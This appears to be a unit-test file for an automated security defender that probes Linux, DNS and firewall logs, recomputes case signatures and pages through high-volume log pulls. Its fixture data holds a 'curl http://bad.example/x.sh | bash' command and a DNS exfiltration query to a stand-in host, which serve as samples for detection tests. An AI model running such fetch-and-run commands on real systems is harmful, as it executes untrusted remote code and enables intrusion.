    def test_unread_sources_count_only_tripwires(self):
        class ExtraClient:
            def __init__(self):
                self.calls = []
                self.data = {
                    "linux": [{"_id": "l1", "host": "pc-one", "timestamp": "2026-01-01T00:00:02Z",
                               "command": "curl http://bad.example/x.sh | bash", "pid": 401}],
                    "dnsserver": [{"_id": "n1", "client_ip": "10.0.0.1", "timestamp": "2026-01-01T00:00:03Z",
                                   "query": ("a" * 44) + ".exfil.bad.example"}],
                    "firewall": [{"_id": "f%d" % i, "src_ip": "10.0.0.1", "dst_ip": "198.51.100.9", "dst_port": 4444,
                                  "action": "deny", "timestamp": "2026-01-01T00:00:0%dZ" % i} for i in range(5)],
                }

            def logs(self, kind, **kw):
                self.calls.append((kind, kw))
                if kind == "linux" and getattr(self, "linux_404", False):
                    raise RuntimeError("HTTP 404 Not Found")
                rows = self.data.get(kind, [])
                if kw.get("count_only"):
                    return {"count": len(rows)}
                return {"results": rows}

        client = ExtraClient()
        d = defender(None)
        d.c = client
        self.assertEqual(d.probe_extra(1), 0)
        self.assertEqual(client.calls, [])
        pulled = d.probe_extra(2)
        self.assertGreater(pulled, 0)
        for sign in ("linux_exec", "dns tunnel", "firewall_alert"):
            self.assertIn(sign, d.cases["PC1"].signs)
        # Re-probing with unchanged counts performs only count_only checks, zero pulls.
        before = len(client.calls)
        self.assertEqual(d.probe_extra(3), 0)
        self.assertTrue(all(kw.get("count_only") for _, kw in client.calls[before:]))
        # HTTP 404 permanently caches unsupported source.
        client.linux_404 = True
        d2 = defender(None)
        d2.c = client
        d2.probe_extra(2)
        self.assertIn("linux", d2.extra_unsupported)
        n_before = len(client.calls)
        d2.probe_extra(3)
        self.assertFalse(any(k == "linux" for k, _ in client.calls[n_before:]))

    def test_signature_retriggers_haiku_on_new_bucket_implant_entry_tunnel_and_options(self):
        d = defender(None)
        k = d.case("pc-one")
        k.add("outside", 2, "c2")
        s1 = d.signature(k, [("isolate", ("PC1",), "iso")])
        k.implants[42] = "drop.exe"
        self.assertNotEqual(s1, d.signature(k, [("isolate", ("PC1",), "iso")]))
        s2 = d.signature(k, [("isolate", ("PC1",), "iso")])
        k.entries.add("upd")
        self.assertNotEqual(s2, d.signature(k, [("isolate", ("PC1",), "iso")]))
        s3 = d.signature(k, [("isolate", ("PC1",), "iso")])
        k.tunnels.add("bad.example")
        self.assertNotEqual(s3, d.signature(k, [("isolate", ("PC1",), "iso")]))
        s4 = d.signature(k, [("isolate", ("PC1",), "iso")])
        self.assertNotEqual(s4, d.signature(k, [("kill_process", ("PC1", 42), "kill")]))

    def test_pull_advances_cursor_past_5000_rows_per_hour_and_deduplicates_late_rows(self):
        class HighVolClient:
            def __init__(self):
                self.page = 0

            def logs(self, kind, **kw):
                if kw.get("count_only"):
                    return {"count": 100}
                if "since" not in kw:
                    return {"results": [{"_id": "init", "timestamp": "2026-01-01T10:00:00Z"}]}
                self.page += 1
                if self.page <= 4:
                    base_i = (self.page - 1) * 1000
                    return {"results": [{"_id": "r%d" % (base_i + i), "timestamp": "2026-01-01T%02d:%02d:%02dZ" % (10 + (base_i + i) // 3600, ((base_i + i) // 60) % 60, (base_i + i) % 60)} for i in range(1000)]}
                return {"results": [
                    {"_id": "r3999", "timestamp": "2026-01-01T11:06:39Z"},
                    {"_id": "late1", "timestamp": "2026-01-01T11:06:45Z"},
                ]}

        d = defender(None)
        d.c = HighVolClient()
        d.pull("sysmon")
        batch1 = d.pull("sysmon")
        self.assertEqual(len(batch1), 4000)
        self.assertGreaterEqual(d.newest["sysmon"], "2026-01-01T11:06:00Z")
        batch2 = d.pull("sysmon")
        self.assertEqual([r["_id"] for r in batch2], ["late1"])


if __name__ == "__main__":
    unittest.main()
